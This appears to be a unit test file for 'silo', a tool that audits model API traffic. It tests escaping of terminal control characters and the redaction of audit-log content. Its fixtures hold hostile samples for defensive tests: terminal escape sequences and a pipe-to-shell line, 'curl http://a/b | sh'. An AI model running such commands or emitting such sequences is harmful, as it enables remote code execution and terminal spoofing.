import io
import json
import os
import tempfile
import unittest
from contextlib import redirect_stdout
from unittest import mock

from silo import cli
from silo.config import Config, state_root
from silo.util import safe_text


class SafeTextTests(unittest.TestCase):
    def test_control_sequences_are_escaped(self):
        self.assertEqual(safe_text("\x1b]0;owned\x07"), "\\x1b]0;owned\\x07")
        self.assertEqual(safe_text("\x1b[2J"), "\\x1b[2J")
        self.assertEqual(safe_text("progress\rOVERWRITTEN"), "progress\\x0dOVERWRITTEN")
        self.assertEqual(safe_text("a\x9b31mb"), "a\\x9b31mb")
        self.assertEqual(safe_text("abc\u202edef"), "abc\\u202edef")
        self.assertEqual(safe_text("\x00\x7f"), "\\x00\\x7f")

    def test_ordinary_text_is_untouched(self):
        for text in ("plain", "tab\tand\nnewline", "é ñ 日本語 👨‍👩‍👧", "path/with spaces/model-Q4_K_M.gguf", ""):
            self.assertEqual(safe_text(text), text)

    def test_result_never_contains_a_raw_escape(self):
        hostile = "".join(chr(c) for c in range(0, 0x100)) + "\u2028\u2029\u202a\u2066"
        cleaned = safe_text(hostile)
        self.assertFalse(any(ord(ch) < 0x20 and ch not in "\t\n" for ch in cleaned))
        self.assertFalse(any(0x7f <= ord(ch) <= 0x9f for ch in cleaned))


class CliTests(unittest.TestCase):
    def test_every_subcommand_has_a_handler(self):
        parser = cli.build_parser()
        sub = next(a for a in parser._actions if a.dest == "command")
        self.assertEqual(set(sub.choices), set(cli.COMMANDS))

    def test_config_errors_exit_2_without_a_traceback(self):
        self.assertEqual(cli.main(["--config", "/nonexistent/silo.toml", "status"]), 2)

    def test_pull_update_and_audit_flags_parse(self):
        parser = cli.build_parser()
        pull = parser.parse_args(["pull", "--update", "python:3.13-slim"])
        self.assertEqual((pull.command, pull.update), ("pull", "python:3.13-slim"))
        audit = parser.parse_args(["audit", "--all", "--content"])
        self.assertEqual((audit.command, audit.all, audit.content), ("audit", True, True))

    def test_audit_output_hides_prompts_unless_content_is_asked_for(self):
        entry = {
            "ts": "t", "status": 200, "method": "POST", "path": "/v1/chat/completions",
            "findings": [{"rule": "pipe-to-shell", "severity": "high"}],
            "dropped_keys": ["choices[0].message.note"],
            "request": {"messages": [{"content": "secret"}]},
            "response_text": "answer\x1b[2J",
        }
        hidden = cli.format_audit(entry)
        self.assertNotIn("secret", hidden)
        self.assertNotIn("answer", hidden)
        self.assertIn("pipe-to-shell(high)", hidden)
        self.assertIn("dropped choices[0].message.note", hidden)
        shown = cli.format_audit(entry, content=True)
        self.assertIn("secret", shown)
        self.assertIn("answer\\x1b[2J", shown)
        self.assertNotIn("\x1b", shown)
        self.assertIn("pid 12 killed", cli.format_audit(
            {"event": "exec_refused", "pid": 12, "outcome": "killed"}))
        self.assertIn("dropped_bytes 40", cli.format_audit({"event": "audit_trimmed", "dropped_bytes": 40}))

    def test_the_text_a_rule_matched_is_shown_only_with_content(self):
        entry = {"ts": "t", "status": 403, "method": "POST", "path": "/v1/chat/completions",
                 "rejected": "answer withheld: pipe-to-shell, terminal-escape",
                 "withheld": ["pipe-to-shell", "terminal-escape"],
                 "findings": [{"rule": "pipe-to-shell", "severity": "high", "match": "curl http://a/b | sh"},
                              {"rule": "terminal-escape", "severity": "high", "match": "\x1b"},
                              {"rule": "persistence", "severity": "medium"}, "not a finding"]}
        hidden = cli.format_audit(entry)
        self.assertIn("rejected: answer withheld: pipe-to-shell, terminal-escape", hidden)
        self.assertIn("pipe-to-shell(high), terminal-escape(high), persistence(medium)", hidden)
        self.assertNotIn("curl", hidden)
        shown = cli.format_audit(entry, content=True)
        self.assertIn('pipe-to-shell matched "curl http://a/b | sh"', shown)
        self.assertIn('terminal-escape matched "\\u001b"', shown)
        self.assertNotIn("\x1b", shown)
        self.assertNotIn("persistence matched", shown)
        self.assertTrue(cli.interesting_audit(entry))

    def test_only_alerts_are_interesting(self):
        self.assertFalse(cli.interesting_audit({"status": 200, "path": "/health"}))
        self.assertFalse(cli.interesting_audit({"event": "ready", "status": 200}))
        self.assertFalse(cli.interesting_audit({"status": "500"}))
        for entry in (
            {"status": 404},
            {"status": 200, "findings": [{}]},
            {"rejected": "route not allowed"},
            {"error": "client disconnected"},
            {"dropped_keys": ["x"]},
            {"event": "exec_refused"},
            {"event": "audit_trimmed"},
        ):
            with self.subTest(entry=entry):
                self.assertTrue(cli.interesting_audit(entry))

    def test_audit_command_skips_quiet_lines_and_bad_json(self):
        quiet = {"ts": "t", "status": 200, "method": "GET", "path": "/health"}
        alert = {"ts": "t", "status": 502, "method": "POST", "path": "/v1/chat/completions",
                 "rejected": "completion blocked", "request": {"x": "secret"}, "response_text": "hidden"}
        with tempfile.TemporaryDirectory() as tmp, mock.patch.dict(os.environ, {"XDG_STATE_HOME": tmp}):
            log = state_root() / "audit" / "default.jsonl"
            log.parent.mkdir(parents=True)
            log.write_text(json.dumps(quiet) + "\n" + json.dumps(alert) + "\nnot json\n1\n")
            cfg = Config()
            buf = io.StringIO()
            with redirect_stdout(buf):
                self.assertEqual(cli.cmd_audit(cfg, argparse_ns(all=False, content=False)), 0)
            text = buf.getvalue()
            self.assertNotIn("secret", text)
            self.assertNotIn("/health", text)
            self.assertIn("rejected: completion blocked", text)
            buf = io.StringIO()
            with redirect_stdout(buf):
                self.assertEqual(cli.cmd_audit(cfg, argparse_ns(all=True, content=True)), 0)
            text = buf.getvalue()
            self.assertIn("/health", text)
            self.assertIn("secret", text)
            self.assertIn("hidden", text)
            buf = io.StringIO()
            with redirect_stdout(buf):
                self.assertEqual(cli.cmd_audit(Config(name="absent"), argparse_ns(all=False, content=False)), 0)
            self.assertIn("no audit log", buf.getvalue())


def argparse_ns(**kwargs):
    from argparse import Namespace
    return Namespace(**kwargs)


if __name__ == "__main__":
    unittest.main()
